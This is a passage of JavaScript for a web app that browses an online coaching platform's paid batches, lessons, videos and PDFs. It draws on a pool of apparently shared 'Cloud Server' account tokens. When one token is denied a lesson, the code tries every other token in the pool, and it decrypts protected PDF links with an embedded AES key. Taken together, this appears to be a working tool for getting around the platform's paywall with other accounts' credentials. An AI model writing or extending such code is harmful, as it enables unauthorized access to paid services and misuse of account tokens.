        localStorage.removeItem(STORAGE_TOKENS_KEY);
        localStorage.removeItem(STORAGE_PROFILE_KEY);
        USER_TOKENS = [];
        USER_PROFILE = null;
        globalPaidBatchesCache = null;
        closeProfileModal();
        updateTokenBadge();
        goHomeHub();
        openLoginModal();
    }
}

function decryptAppX(encStr) {
    if (!encStr || typeof encStr !== "string") return "";
    if (encStr.startsWith("http")) return encStr.trim();
    if (!encStr.includes(":")) return encStr.trim();
    try {
        const [cipherB64, ivB64] = encStr.split(":");
        const cipherParams = CryptoJS.lib.CipherParams.create({
            ciphertext: CryptoJS.enc.Base64.parse(cipherB64.replace(/\\\//g, "/"))
        });
        const iv = CryptoJS.enc.Base64.parse(ivB64);
        const dec = CryptoJS.AES.decrypt(cipherParams, AES_KEY, {
            iv: iv, mode: CryptoJS.mode.CBC, padding: CryptoJS.pad.Pkcs7
        });
        return dec.toString(CryptoJS.enc.Utf8).replace(/[\x00-\x1F\x7F]/g, "").trim();
    } catch {
        return "";
    }
}

function resolvePdfUrl(encPdf, signedPdf) {
    const dec = decryptAppX(encPdf);
    if (dec && dec.startsWith("http")) return dec;
    if (signedPdf && signedPdf.startsWith("http")) return signedPdf;
    return signedPdf || dec || "";
}

function formatDurationLabel(sec) {
    const n = parseInt(sec, 10);
    if (!n || n <= 0) return "";
    const h = Math.floor(n / 3600);
    const m = Math.floor((n % 3600) / 60);
    return h > 0 ? `${h}h ${m}m` : `${m} mins`;
}

// =====================================================
// FALLBACK DB & APP STATE
// =====================================================
const DB = {
    fallbackCbtQuestions: []
};

let state = {
    currentSlide: "slideHome",
    previousSlide: "slideHome",
    cat: "paid",
    view: "batches",
    courseId: "",
    courseSlug: "",
    courseName: "",
    activeTokenObj: USER_TOKENS[0],
    courseTokenMap: {},
    seriesTokenMap: {},
    courseTestSeriesMap: {},
    subjectId: null,
    subjectName: "",
    topicId: null,
    topicName: "",
    currentLectureKeys: [],
    mediaMap: {},
    activeKey: null,
    currentPdfUrl: "",
    inlinePdfUrl: "",
    tsMode: "paid_ts",
    activeComboId: null,
    activeComboTitle: "",
    activeSeriesId: null,
    activeSeriesTitle: "",
    activeTsSubId: null,
    activeTsSubName: "",
    testMap: {},
    cbtTest: null,
    cbtQuestions: [],
    cbtCurrentIdx: 0,
    cbtResponses: {},
    cbtSubmitted: false,
    cbtTimerId: null,
    cbtSecondsLeft: 0
};

// =====================================================
// SLIDE NAVIGATION ENGINE
// =====================================================
function showSlide(slideId) {
    if (!enforceCompulsoryLogin()) return;

    if (state.currentSlide !== slideId) state.previousSlide = state.currentSlide;
    state.currentSlide = slideId;

    ["slideHome", "slideExplorer", "slidePlayer", "slideTestAttempt", "slideTokens", "slidePdf"].forEach(id => {
        const el = document.getElementById(id);
        if (!el) return;
        if (id === slideId) {
            el.classList.remove("hidden-slide");
            el.classList.add("active-slide");
        } else {
            el.classList.remove("active-slide");
            el.classList.add("hidden-slide");
        }
    });

    const topNav = document.getElementById("topHeaderNav");
    if (topNav) topNav.classList.toggle("hidden", slideId !== "slideHome");
    window.scrollTo({ top: 0, behavior: "smooth" });
}

function goHomeHub() {
    if (!enforceCompulsoryLogin()) return;
    if (typeof stopPlayer === "function") stopPlayer();
    if (state.cbtTimerId) clearInterval(state.cbtTimerId);
    if (window.tcsTimerInterval) clearInterval(window.tcsTimerInterval);
    showSlide("slideHome");
}

function openTokenSlide() {
    if (!enforceCompulsoryLogin()) return;
    renderTokenManagerList();
    showSlide("slideTokens");
}

function openExplorerSlide(cat) {
    if (!enforceCompulsoryLogin()) return;
    state.cat = cat;
    showSlide("slideExplorer");
    if (cat === "paid") renderPaidBatches();
    else renderFreeBatches();
}

function handleGlobalBack() {
    if (state.currentSlide === "slidePdf") return closePdfSlide();
    if (state.currentSlide === "slidePlayer") return closePlayerBox();
    if (state.currentSlide === "slideTestAttempt") return exitCbtTest();
    if (state.currentSlide === "slideTokens") return goHomeHub();

    if (state.currentSlide === "slideExplorer") {
        if (state.view === "ts_tests") {
            if (state.activeTsSubId === "-1") {
                if (state.activeComboId) {
                    openTestSeriesSubjects(state.activeComboId, state.activeComboTitle || "Combo Series", null);
                } else {
                    openTestSeriesExplorer(state.tsMode);
                }
            } else {
                openTestSeriesSubjects(state.activeSeriesId, state.activeSeriesTitle, state.activeComboId);
            }
            return;
        }
        if (state.view === "ts_subjects") {
            if (state.activeComboId && String(state.activeComboId) !== String(state.activeSeriesId)) {
                openTestSeriesSubjects(state.activeComboId, state.activeComboTitle || "Combo Series", null);
            } else {
                openTestSeriesExplorer(state.tsMode);
            }
            return;
        }
        if (state.view === "ts_combo") {
            state.activeComboId = null;
            return openTestSeriesExplorer(state.tsMode);
        }
        if (state.view === "ts_list") return goHomeHub();
        if (state.view === "batch_ts_tests") return loadCourseTab("tests");

        if (state.view === "lectures") {
            openPaidTopics(state.subjectId, state.subjectName);
        } else if (state.view === "topics") {
            if (state.cat === "paid") openPaidCourse(state.courseId, state.courseName, state.courseSlug);
            else openFreeCourse(state.courseId, state.courseName, state.courseSlug);
        } else if (state.view === "subjects" || state.view === "batch_ts_subjects") {
            if (state.cat === "paid") renderPaidBatches();
            else renderFreeBatches();
        } else {
            goHomeHub();
        }
    }
}

// =====================================================
// BATCHES & COURSES (USER + MONGODB CLOUD SERVER MERGED)
// =====================================================
async function renderPaidBatches(forceRefresh = false) {
    if (!enforceCompulsoryLogin()) return;
    state.view = "batches";
    document.getElementById("subTabs").classList.add("hidden");
    document.getElementById("crumbText").textContent = "User + Cloud Server Batches";
    document.getElementById("headingText").textContent = "🎓 Purchased Paid Batches";

    const grid = document.getElementById("mainGrid");

    if (!forceRefresh && globalPaidBatchesCache && globalPaidBatchesCache.length > 0) {
        grid.innerHTML = "";
        renderBatchesGrid(globalPaidBatchesCache, grid);
        return;
    }

    grid.innerHTML = `<div class="col-span-full py-12 text-center font-extrabold text-slate-800">🔄 User & Cloud Server batches load ho rahe hain...</div>`;

    const allTokensToFetch = await getAllTokensForCourses(true);
    const mergedMap = new Map();

    const mergeCourseEntry = (entry) => {
        const cid = String(entry.id || "").trim();
        if (!cid) return;
        const existing = mergedMap.get(cid);
        if (!existing) {
            mergedMap.set(cid, entry);
            state.courseTokenMap[cid] = entry._boundTokenObj;
            return;
        }
        if (existing.isExpired && !entry.isExpired) {
            mergedMap.set(cid, entry);
            state.courseTokenMap[cid] = entry._boundTokenObj;
        }
    };

    const fetchCoursesForSingleToken = async (tokObj) => {
        const [purchasesJson, ownedIdsJson] = await Promise.all([
            fetchNewApiJSON(`/api/v1/app/me/purchases`, tokObj),
            fetchNewApiJSON(`/api/v1/app/me/course-ids`, tokObj)
        ]);

        const ownedIds = (ownedIdsJson && Array.isArray(ownedIdsJson.ids)) ? ownedIdsJson.ids.map(String) : [];
        const ownedIdSet = new Set(ownedIds);
        const items = (purchasesJson && Array.isArray(purchasesJson.items)) ? purchasesJson.items : [];
        const tokenSeenIds = new Set();

        const badgeLabel = tokObj.isAdmin ? "☁️ Cloud Server" : `🔑 ${tokObj.label || "My Account"}`;

        items.forEach(item => {
            const p = item.product;
            if (!p || p.type !== "course") return;

            const cid = String(p.appId || p.id || "").trim();
            if (!cid) return;
            tokenSeenIds.add(cid);
            if (p.id) tokenSeenIds.add(String(p.id));

            const isActiveOwned = ownedIdSet.size === 0 ? !item.isExpired : (ownedIdSet.has(cid) || ownedIdSet.has(String(p.id)));
            mergeCourseEntry({
                id: cid,
                product_id: String(p.id || cid),
                slug: p.slug || "",
                course_name: p.title || "RWA Paid Batch",
                exam_logo: (p.thumbnailUrl || "").replace(/\\\//g, "/"),
                isExpired: Boolean(item.isExpired) && !isActiveOwned,
                expiresAt: item.expiresAt || "",
                _boundTokenObj: tokObj,
                _badgeText: badgeLabel
            });
        });

        const missingIds = ownedIds.filter(id => !tokenSeenIds.has(id));
        if (missingIds.length > 0) {
            const extraDetails = await Promise.all(
                missingIds.map(async id => {
                    let c = await fetchNewApiJSON(`/api/v1/digital-courses/paid-courses/${id}`, tokObj);
                    if (!c || !c.id) {
                        c = await fetchNewApiJSON(`/api/v1/digital-courses/paid-courses/owned/${id}`, tokObj);
                    }
                    return { id, data: c };
                })
            );

            extraDetails.forEach(({ id, data }) => {
                const cid = String((data && data.id) || id).trim();
                mergeCourseEntry({
                    id: cid,
                    product_id: cid,
                    slug: (data && data.slug) || "",
                    course_name: (data && data.title) || `RWA Paid Batch #${cid}`,
                    exam_logo: ((data && data.thumbnailUrl) || "").replace(/\\\//g, "/"),
                    isExpired: false,
                    expiresAt: "",
                    _boundTokenObj: tokObj,
                    _badgeText: badgeLabel
                });
            });
        }
    };

    for (let i = 0; i < allTokensToFetch.length; i += 5) {
        await Promise.all(allTokensToFetch.slice(i, i + 5).map(fetchCoursesForSingleToken));
    }

    const mergedCourses = Array.from(mergedMap.values()).sort((a, b) => Number(a.isExpired) - Number(b.isExpired));
    globalPaidBatchesCache = mergedCourses;

    const cloudCount = lastCloudStats.v1Active;
    document.getElementById("crumbText").textContent = cloudCount > 0
        ? `User + ${cloudCount} Cloud Server Token(s)`
        : `User Account (${lastCloudStats.legacySkipped} Old DB Tokens Skipped)`;

    grid.innerHTML = "";
    if (mergedCourses.length === 0) {
        grid.innerHTML = `<div class="col-span-full sky-card p-8 text-center font-extrabold text-slate-800">
            ❌ Abhi koi active v1 paid batch nahi mila.<br>
            <span class="text-xs font-semibold text-slate-500 mt-1 block">Cloud DB: ${lastCloudStats.v1Active} Active v1 tokens, ${lastCloudStats.legacySkipped} old TeachX tokens.</span>
            <button onclick="openExplorerSlide('free')" class="btn-watch text-xs mt-4">Browse All RWA Courses ➔</button>
        </div>`;
        return;
    }

    renderBatchesGrid(mergedCourses, grid);
}

function renderBatchesGrid(mergedCourses, grid) {
    mergedCourses.forEach(c => {
        const logo = c.exam_logo || `https://placehold.co/600x320/0284c7/ffffff?text=Batch+${c.id}`;
        const safeName = (c.course_name || "RWA Paid Batch").replace(/'/g, "");
        const safeSlug = (c.slug || "").replace(/'/g, "");
        const statusPill = c.isExpired
            ? `<span class="px-2 py-0.5 rounded-full bg-rose-100 text-rose-700 text-[10px] font-black">EXPIRED</span>`
            : `<span class="px-2.5 py-0.5 rounded-full bg-emerald-100 text-emerald-800 text-[10px] font-black">BATCH #${c.id}</span>`;

        grid.innerHTML += `
            <div onclick="openPaidCourse('${c.id}', '${safeName}', '${safeSlug}')" class="grid-card overflow-hidden cursor-pointer flex flex-col justify-between">
                <div>
                    <img src="${logo}" onerror="this.src='https://placehold.co/600x320/0284c7/ffffff?text=RWA+Batch'" class="w-full h-44 object-cover">
                    <div class="p-4">
                        <div class="flex justify-between items-center gap-2">
                            ${statusPill}
                            <span class="text-[10px] font-extrabold text-sky-700 truncate">${c._badgeText}</span>
                        </div>
                        <h3 class="font-black text-base text-slate-900 mt-2">${c.course_name}</h3>
                    </div>
                </div>
                <div class="px-4 pb-4">
                    <div class="btn-watch w-full text-center text-xs">Open Subjects & Batch Tests ➔</div>
                </div>
            </div>`;
    });
}

async function renderFreeBatches() {
    if (!enforceCompulsoryLogin()) return;
    state.view = "batches";
    document.getElementById("subTabs").classList.add("hidden");
    document.getElementById("crumbText").textContent = "All RWA Courses";
    document.getElementById("headingText").textContent = "🆓 Free & All Courses";

    const grid = document.getElementById("mainGrid");
    grid.innerHTML = `<div class="col-span-full py-10 text-center font-bold text-slate-700">🔄 Courses load ho rahe hain...</div>`;

    const primaryTok = USER_TOKENS[0];
    let list = [];

    const [v1Free, v1PaidCatalog] = await Promise.all([
        fetchNewApiJSON(`/api/v1/digital-courses/free-courses?limit=30`, primaryTok),
        fetchNewApiJSON(`/api/v1/digital-courses/paid-courses?limit=30`, null)
    ]);

    if (v1Free && Array.isArray(v1Free.items) && v1Free.items.length > 0) {
        list = v1Free.items.map(c => ({
            id: String(c.id),
            slug: c.slug || "",
            course_name: c.title || "Free Course",
            exam_logo: (c.thumbnailUrl || "").replace(/\\\//g, "/"),
            badge: "FREE BATCH"
        }));
    } else if (v1PaidCatalog && Array.isArray(v1PaidCatalog.items) && v1PaidCatalog.items.length > 0) {
        list = v1PaidCatalog.items.map(c => ({
            id: String(c.id),
            slug: c.slug || "",
            course_name: c.title || "RWA Course",
            exam_logo: (c.thumbnailUrl || "").replace(/\\\//g, "/"),
            badge: c.hasDemo ? "DEMO AVAILABLE" : (c.validityLabel || "COURSE")
        }));
    }

    grid.innerHTML = "";
    if (!list.length) {
        grid.innerHTML = `<div class="col-span-full sky-card p-10 text-center font-bold text-slate-600">Abhi koi course load nahi hua.</div>`;
        return;
    }

    list.forEach(c => {
        const cid = String(c.id);
        const name = (c.course_name || "Course").replace(/'/g, "");
        const slug = (c.slug || "").replace(/'/g, "");
        const logo = c.exam_logo || "https://placehold.co/600x320/059669/ffffff?text=RWA+Course";
        if (!state.courseTokenMap[cid]) state.courseTokenMap[cid] = primaryTok;
        grid.innerHTML += `
            <div onclick="openFreeCourse('${cid}', '${name}', '${slug}')" class="grid-card overflow-hidden cursor-pointer flex flex-col justify-between">
                <img src="${logo}" onerror="this.src='https://placehold.co/600x320/059669/ffffff?text=RWA+Course'" class="w-full h-44 object-cover">
                <div class="p-4">
                    <span class="px-2.5 py-0.5 rounded-full bg-teal-100 text-teal-800 text-[10px] font-black">${c.badge || "COURSE"}</span>
                    <h3 class="font-black text-base text-slate-900 mt-2">${c.course_name}</h3>
                    <div class="btn-watch w-full text-center text-xs mt-3">Open Subjects ➔</div>
                </div>
            </div>`;
    });
}

function openPaidCourse(id, name, slug = "") {
    const cid = String(id).trim();
    state.cat = "paid";
    state.courseId = cid;
    state.courseSlug = slug || "";
    state.courseName = name;
    state.activeTokenObj = getCourseBoundToken(cid);
    window.ACTIVE_PLAYER_TOKEN = state.activeTokenObj ? state.activeTokenObj.token : "";

    document.getElementById("subTabs").classList.remove("hidden");
    document.getElementById("crumbText").textContent = `Batch #${cid}`;
    document.getElementById("headingText").textContent = name;
    loadCourseTab("subjects");
}

async function openFreeCourse(id, name, slug = "") {
    const cid = String(id).trim();
    state.cat = "free";
    state.courseId = cid;
    state.courseSlug = slug || "";
    state.courseName = name;
    state.activeTokenObj = getCourseBoundToken(cid);

    document.getElementById("subTabs").classList.remove("hidden");
    document.getElementById("crumbText").textContent = `Course #${cid}`;
    document.getElementById("headingText").textContent = name;
    loadCourseTab("subjects");
}

async function loadCourseTab(tab) {
    ["subjects", "live", "tests", "telegram"].forEach(t => {
        const el = document.getElementById("sub_" + t);
        if (el) el.className = (t === tab) ? "tab-pill active-pill" : "tab-pill";
    });
    const grid = document.getElementById("mainGrid");
    grid.innerHTML = `<div class="col-span-full py-10 text-center font-bold text-slate-700">🔄 Please waiting....</div>`;

    const batchTok = getCourseBoundToken(state.courseId);
    state.activeTokenObj = batchTok;

    if (tab === "subjects") {
        state.view = "subjects";
        let rawSubs = await fetchPaginatedItems(`/api/v1/digital-courses/paid-courses/${state.courseId}/subjects?limit=50`, batchTok);
        if (!rawSubs.length) {
            rawSubs = await fetchPaginatedItems(`/api/v1/digital-courses/paid-courses/owned/${state.courseId}/subjects?limit=50`, batchTok);
        }

        const subs = rawSubs.map(s => ({
            subjectid: String(s.id || s.subjectid || ""),
            subject_name: s.title || s.name || s.subject_name || "Subject",
            lessonCount: s.lessonCount || 0,
            subject_logo: (s.thumbnailUrl || s.imageUrl || s.subject_logo || "").replace(/\\\//g, "/")
        }));

        grid.innerHTML = "";
        if (!subs.length) {
            grid.innerHTML = `<div class="col-span-full sky-card p-10 text-center font-bold text-slate-600">Is batch mein abhi koi subject uplabdh nahi hai.</div>`;
            return;
        }

        subs.forEach(s => {
            const name = s.subject_name || "Subject";
            const logo = s.subject_logo || `https://placehold.co/80x80/0284c7/ffffff?text=${encodeURIComponent(name.slice(0, 3))}`;
            grid.innerHTML += `
                <div onclick="openPaidTopics('${s.subjectid}', '${name.replace(/'/g, "")}')" class="grid-card p-4 flex items-center gap-4 cursor-pointer">
                    <img src="${logo}" onerror="this.src='https://placehold.co/80x80/0284c7/ffffff?text=SUB'" class="w-16 h-16 rounded-2xl object-cover shadow-md">
                    <div class="flex-1 min-w-0">
                        <div class="flex items-center gap-2 flex-wrap">
                            <span class="px-2 py-0.5 rounded bg-sky-100 text-sky-800 text-[10px] font-black">SUBJECT #${s.subjectid}</span>
                            ${s.lessonCount ? `<span class="text-[10px] font-extrabold text-emerald-700">🎬 ${s.lessonCount} Classes</span>` : ""}
                        </div>
                        <h4 class="font-black text-base text-slate-900 mt-1 truncate">${name}</h4>
                        <p class="text-xs text-blue-600 font-extrabold mt-1">Explore Chapters ➔</p>
                    </div>
                </div>`;
        });
    } else if (tab === "live") {
        const courseDetail = await fetchNewApiJSON(`/api/v1/digital-courses/paid-courses/${state.courseId}`, batchTok);
        grid.innerHTML = "";
        if (courseDetail && courseDetail.demoLessonId) {
            renderLectureList([{
                id: String(courseDetail.demoLessonId),
                title: `${state.courseName} — Demo Class`,
                hasVideo: true,
                pdfCount: 2,
                thumbnailUrl: courseDetail.thumbnailUrl || ""
            }], batchTok);
        } else {
            grid.innerHTML = `<div class="col-span-full sky-card p-10 text-center font-bold text-slate-600">Abhi koi live ya demo class scheduled nahi hai.</div>`;
        }
    } else if (tab === "tests") {
        state.view = "batch_ts_subjects";
        const res = await fetchNewApiJSON(`/api/v1/app/me/courses/${state.courseId}/test-series`, batchTok);
        let items = (res && Array.isArray(res.items)) ? res.items : [];

        if (!items.length) {
            const cDetail = await fetchNewApiJSON(`/api/v1/digital-courses/paid-courses/${state.courseId}`, batchTok);
            if (cDetail && Array.isArray(cDetail.includedTestSeries)) {
                items = cDetail.includedTestSeries;
            }
        }

        grid.innerHTML = "";
        if (!items.length) {
            grid.innerHTML = `<div class="col-span-full sky-card p-10 text-center font-bold text-slate-600">Is batch ke saath abhi koi test series linked nahi hai.</div>`;
            return;
        }

        items.forEach(ts => {
            state.seriesTokenMap[String(ts.id)] = batchTok;
            const title = (ts.title || "Batch Test Series").replace(/'/g, "");
            const logo = (ts.thumbnailUrl || "https://placehold.co/600x320/4f46e5/ffffff?text=Batch+Tests").replace(/\\\//g, "/");
            grid.innerHTML += `
                <div onclick="openTestSeriesSubjects('${ts.id}', '${title}', null)" class="grid-card overflow-hidden cursor-pointer flex flex-col justify-between">
                    <div>
                        <img src="${logo}" onerror="this.src='https://placehold.co/600x320/4f46e5/ffffff?text=Batch+Tests'" class="w-full h-40 object-cover">
                        <div class="p-4">
                            <div class="flex justify-between items-center gap-2">
                                <span class="px-2.5 py-0.5 rounded-full bg-indigo-100 text-indigo-800 text-[10px] font-black">SERIES #${ts.id}</span>
                                ${ts.testCount ? `<span class="text-[10px] font-bold text-emerald-700">📝 ${ts.testCount} Tests</span>` : ""}
                            </div>
                            <h4 class="font-black text-base text-slate-900 mt-1.5">${ts.title}</h4>
                        </div>
                    </div>
                    <div class="px-4 pb-4"><div class="btn-watch w-full text-center text-xs">Open Batch Tests ➔</div></div>
                </div>`;
        });
    } else if (tab === "telegram") {
        grid.innerHTML = `
            <div class="col-span-full grid-card p-6 flex flex-wrap justify-between items-center gap-4">
                <div>
                    <span class="text-xs font-black text-blue-600 uppercase">Official Community</span>
                    <h4 class="font-black text-lg text-slate-900">✈️ RWA Batch Doubt Group</h4>
                </div>
                <a href="https://t.me/+ACPxjpf6oKQxM2U1" target="_blank" class="btn-watch text-xs no-underline px-5 py-3">Join Telegram ➔</a>
            </div>`;
    }
}

// =====================================================
// CHAPTERS (TOPICS)
// =====================================================
async function openPaidTopics(subId, subName) {
    state.view = "topics";
    state.subjectId = String(subId);
    state.subjectName = subName;
    document.getElementById("subTabs").classList.add("hidden");
    document.getElementById("crumbText").textContent = state.courseName;
    document.getElementById("headingText").textContent = `📂 ${subName}`;

    const batchTok = getCourseBoundToken(state.courseId);
    state.activeTokenObj = batchTok;
    const grid = document.getElementById("mainGrid");
    grid.innerHTML = `<div class="col-span-full py-10 text-center font-bold text-slate-700">🔄 Chapters load ho rahe hain...</div>`;

    let rawChapters = await fetchPaginatedItems(
        `/api/v1/digital-courses/paid-courses/${state.courseId}/subjects/${subId}/chapters?limit=50`,
        batchTok
    );
    if (!rawChapters.length) {
        rawChapters = await fetchPaginatedItems(
            `/api/v1/digital-courses/paid-courses/owned/${state.courseId}/subjects/${subId}/chapters?limit=50`,
            batchTok
        );
    }

    grid.innerHTML = "";
    if (!rawChapters.length) {
        grid.innerHTML = `<div class="col-span-full sky-card p-10 text-center font-bold text-slate-600">Is subject mein abhi koi chapter uplabdh nahi hai.</div>`;
        return;
    }

    rawChapters.forEach(t => {
        const chapId = String(t.id || t.chapterId || t.topicid || "");
        const name = (t.title || t.name || t.topic_name || "Chapter").replace(/'/g, "");
        const count = t.lessonCount || 0;
        grid.innerHTML += `
            <div onclick="openPaidLectures('${chapId}', '${name}')" class="grid-card p-5 flex justify-between items-center gap-3 cursor-pointer">
                <div class="min-w-0 flex-1">
                    <div class="flex items-center gap-2">
                        <span class="text-[10px] font-bold text-sky-700 uppercase">Chapter Folder</span>
                        ${count ? `<span class="px-2 py-0.5 rounded-full bg-emerald-100 text-emerald-800 text-[10px] font-black">${count} Classes</span>` : ""}
                    </div>
                    <h4 class="font-black text-base text-slate-900 mt-1">📁 ${t.title || name}</h4>
                </div>
                <span class="btn-watch text-xs shrink-0">Classes ➔</span>
            </div>`;
    });
}

// =====================================================
// LESSONS (CLASSES)
// =====================================================
async function openPaidLectures(chapId, chapName) {
    state.view = "lectures";
    state.topicId = String(chapId);
    state.topicName = chapName;
    document.getElementById("crumbText").textContent = state.subjectName;
    document.getElementById("headingText").textContent = `🎬 ${chapName}`;

    const batchTok = getCourseBoundToken(state.courseId);
    state.activeTokenObj = batchTok;
    document.getElementById("mainGrid").innerHTML = `<div class="col-span-full py-10 text-center font-bold text-slate-700">🔄 Classes load ho rahi hain...</div>`;

    let rawLessons = await fetchPaginatedItems(
        `/api/v1/digital-courses/paid-courses/${state.courseId}/subjects/${state.subjectId}/chapters/${chapId}/lessons?limit=50`,
        batchTok
    );
    if (!rawLessons.length) {
        rawLessons = await fetchPaginatedItems(
            `/api/v1/digital-courses/paid-courses/owned/${state.courseId}/subjects/${state.subjectId}/chapters/${chapId}/lessons?limit=50`,
            batchTok
        );
    }

    document.getElementById("mainGrid").innerHTML = "";
    renderLectureList(rawLessons, batchTok);
}

function renderLectureList(list, boundTokenObj) {
    const grid = document.getElementById("mainGrid");
    state.currentLectureKeys = [];
    const lectureTok = boundTokenObj || getCourseBoundToken(state.courseId);

    if (!list || !list.length) {
        grid.innerHTML = `<div class="col-span-full sky-card p-10 text-center font-bold text-slate-600">Is chapter mein abhi koi class nahi hai.</div>`;
        return;
    }

    list.forEach((item, i) => {
        const lid = String(item.id || i);
        const key = `lec_${lid}`;
        state.currentLectureKeys.push(key);

        const pdfCount = Number(item.pdfCount || 0);
        const durLabel = formatDurationLabel(item.durationSeconds);
        const thumb = (item.thumbnailUrl || item.thumbnail || "").replace(/\\\//g, "/");

        state.mediaMap[key] = {
            key: key,
            id: lid,
            courseId: state.courseId,
            tokenObj: lectureTok,
            title: item.title || item.Title || "Class Lecture",
            durationLabel: durLabel,
            thumb: thumb,
            hasVideo: item.hasVideo !== false,
            pdfCount: pdfCount,
            accessLoaded: false,
            qualities: {},
            pdf1: "",
            pdf2: ""
        };

        grid.innerHTML += `
            <div class="grid-card overflow-hidden flex flex-col justify-between">
                <div>
                    ${thumb ? `<img src="${thumb}" onerror="this.style.display='none'" class="w-full h-44 object-cover">` : ""}
                    <div class="p-4">
                        <div class="flex justify-between items-center gap-2 flex-wrap">
                            <span class="px-2.5 py-0.5 rounded-full bg-sky-100 text-sky-900 text-[10px] font-black">CLASS #${lid}</span>
                            ${durLabel ? `<span class="text-[11px] font-extrabold text-emerald-700">⏱️ ${durLabel}</span>` : ""}
                        </div>
                        <h4 class="font-black text-base text-slate-900 mt-2">${item.title || item.Title || "Class Lecture"}</h4>
                    </div>
                </div>
                <div class="p-4 pt-2 border-t border-sky-100 flex flex-wrap gap-2">
                    <button onclick="playClassInRwaPlayer('${key}')" class="btn-watch flex-1 text-xs">▶ Watch Video</button>
                    ${pdfCount >= 1 ? `<button onclick="openPdf('${key}', 1)" class="btn-pdf1 text-xs">📄 PDF 1</button>` : ""}
                    ${pdfCount >= 2 ? `<button onclick="openPdf('${key}', 2)" class="btn-pdf2 text-xs">📄 PDF 2</button>` : ""}
                </div>
            </div>`;
    });
}

// =====================================================
// LESSON ACCESS FETCHER (WITH CLOUD SERVER AUTO-FALLBACK)
// =====================================================
async function ensureLessonAccessLoaded(key) {
    const info = state.mediaMap[key];
    if (!info) return null;
    if (info.accessLoaded && (Object.keys(info.qualities).length > 0 || info.pdf1)) {
        return info;
    }

    const endpoint = `/api/v1/digital-courses/paid-courses/lessons/${info.id}/access`;
    const primaryTok = info.tokenObj || getCourseBoundToken(info.courseId);

    let accessData = await fetchNewApiJSON(endpoint, primaryTok);
    let winningTok = primaryTok;

    if (!accessData || (!accessData.video && (!accessData.pdfs || !accessData.pdfs.length))) {
        const allToks = await getAllTokensForCourses();
        const altToks = allToks.filter(t => !primaryTok || t.token !== primaryTok.token);
        const results = await Promise.all(
            altToks.map(async altTok => ({
                tok: altTok,
                data: await fetchNewApiJSON(endpoint, altTok)
            }))
        );
        const hit = results.find(r => r.data && (r.data.video || (Array.isArray(r.data.pdfs) && r.data.pdfs.length > 0)));
        if (hit) {
            accessData = hit.data;
            winningTok = hit.tok;
        }
    }

    if (accessData && typeof accessData === "object") {
        info.tokenObj = winningTok;
        if (info.courseId) state.courseTokenMap[info.courseId] = winningTok;
        state.activeTokenObj = winningTok;

        if (accessData.title) info.title = accessData.title;
        if (accessData.thumbnailUrl) info.thumb = accessData.thumbnailUrl.replace(/\\\//g, "/");

        if (accessData.video && accessData.video.url) {
            const vUrl = String(accessData.video.url).replace(/\\\//g, "/").trim();
            const qMatch = vUrl.match(/\/(1080p|720p|480p|360p|240p)\//i);
            const qLabel = qMatch ? qMatch[1] : "Auto";
            info.qualities[qLabel] = vUrl;
        }

        if (Array.isArray(accessData.pdfs)) {
            if (accessData.pdfs[0] && accessData.pdfs[0].url) {
                info.pdf1 = resolvePdfUrl(accessData.pdfs[0].url, accessData.pdfs[0].url);
            }
            if (accessData.pdfs[1] && accessData.pdfs[1].url) {
                info.pdf2 = resolvePdfUrl(accessData.pdfs[1].url, accessData.pdfs[1].url);
            }
        }

        info.accessLoaded = true;
    }

    return info;
}

// =====================================================
// PLAYER ENGINE
// =====================================================
async function playClassInRwaPlayer(key) {
    state.activeKey = key;
    const info = state.mediaMap[key];
    if (!info) return;

    showSlide("slidePlayer");
    const topTitle = document.getElementById("playerTopTitle");
    if (topTitle) topTitle.textContent = info.title;

    closeInlinePdfAndReset();
    renderNextClassesBelowPlayer(key);

    if (typeof showLoader === "function") showLoader(true);

    const loaded = await ensureLessonAccessLoaded(key);

    const pPdf1 = document.getElementById("playerPdf1");
    const pPdf2 = document.getElementById("playerPdf2");
    if (pPdf1) pPdf1.classList.toggle("hidden", !(loaded && loaded.pdf1));
    if (pPdf2) pPdf2.classList.toggle("hidden", !(loaded && loaded.pdf2));

    const urlInput = document.getElementById("url");
    const validKeys = loaded
        ? Object.keys(loaded.qualities).filter(k => loaded.qualities[k] && !loaded.qualities[k].includes("playlist_eof.m3u8"))
        : [];

    if (validKeys.length > 0 && urlInput) {
        const bestKey = validKeys.find(k => k === "Auto" || k === "720p") || validKeys[0];
        urlInput.value = loaded.qualities[bestKey];
        if (loaded.tokenObj) {
            urlInput.dataset.token = loaded.tokenObj.token;
            urlInput.dataset.userid = loaded.tokenObj.userId || "";
            window.ACTIVE_PLAYER_TOKEN = loaded.tokenObj.token;
        }
        if (typeof start === "function") start();
    } else {
        if (typeof showLoader === "function") showLoader(false);
        alert("🔒 Is class ka video access nahi mila (Yeh batch aapke ya Cloud Server accounts mein purchased nahi hai).");
    }
}

function renderNextClassesBelowPlayer(activeKey) {
    const grid = document.getElementById("nextClassesGrid");
    const countBadge = document.getElementById("nextClassesCount");
    if (!grid) return;

    const allKeys = state.currentLectureKeys || [];
    const currentIndex = allKeys.indexOf(activeKey);
    const orderedNextKeys = currentIndex >= 0
        ? [...allKeys.slice(currentIndex + 1), ...allKeys.slice(0, currentIndex)]
        : allKeys.filter(k => k !== activeKey);

    if (countBadge) countBadge.textContent = `${orderedNextKeys.length} Classes`;
    if (orderedNextKeys.length === 0) {
        grid.innerHTML = `<div class="col-span-full py-6 text-center text-xs font-bold text-slate-500">Is chapter mein yeh aakhri class hai.</div>`;
        return;
    }

    grid.innerHTML = orderedNextKeys.map((k, idx) => {
        const item = state.mediaMap[k];
        if (!item) return "";
        return `
            <div class="grid-card p-3.5 flex flex-col justify-between">
                <div class="flex items-start gap-3">
                    <div class="w-10 h-10 rounded-xl bg-sky-100 text-sky-800 font-black text-xs flex items-center justify-center shrink-0">#${idx + 1}</div>
                    <div class="min-w-0 flex-1">
                        <span class="text-[10px] font-black text-sky-700 uppercase">Up Next</span>
                        <h5 class="font-extrabold text-sm text-slate-900 line-clamp-2 mt-0.5">${item.title}</h5>
                    </div>
                </div>
                <div class="flex gap-2 mt-3 pt-2 border-t border-sky-100">
                    <button onclick="playClassInRwaPlayer('${k}')" class="btn-watch flex-1 text-xs py-2">▶ Play Next</button>
                    ${(item.pdf1 || item.pdfCount >= 1) ? `<button onclick="openInlinePdfForKey('${k}', 1)" class="btn-pdf1 text-xs py-2">📄 PDF</button>` : ""}
                </div>
            </div>`;
    }).join("");
}

window.openActivePlayerPdf = function(num) {
    if (!state.activeKey) return;
    openInlinePdfForKey(state.activeKey, num);
};

window.openInlinePdfForKey = async function(key, num) {
    const info = await ensureLessonAccessLoaded(key);
